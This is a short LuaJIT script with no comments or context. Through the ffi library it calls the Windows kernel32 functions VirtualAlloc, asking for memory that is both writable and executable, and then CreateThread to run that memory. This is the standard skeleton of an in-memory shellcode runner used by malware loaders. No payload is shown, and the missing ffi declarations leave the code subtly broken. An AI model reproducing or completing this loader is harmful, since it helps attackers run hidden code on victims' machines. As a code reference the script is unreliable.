ffi = require("ffi")
k32 = ffi.load("kernel32")
alloc = k32["VirtualAlloc"]
mem = alloc(nil, 4096, (12288), (64))
create = k32["CreateThread"]
th = create(nil, 0, mem, nil, 0, nil)
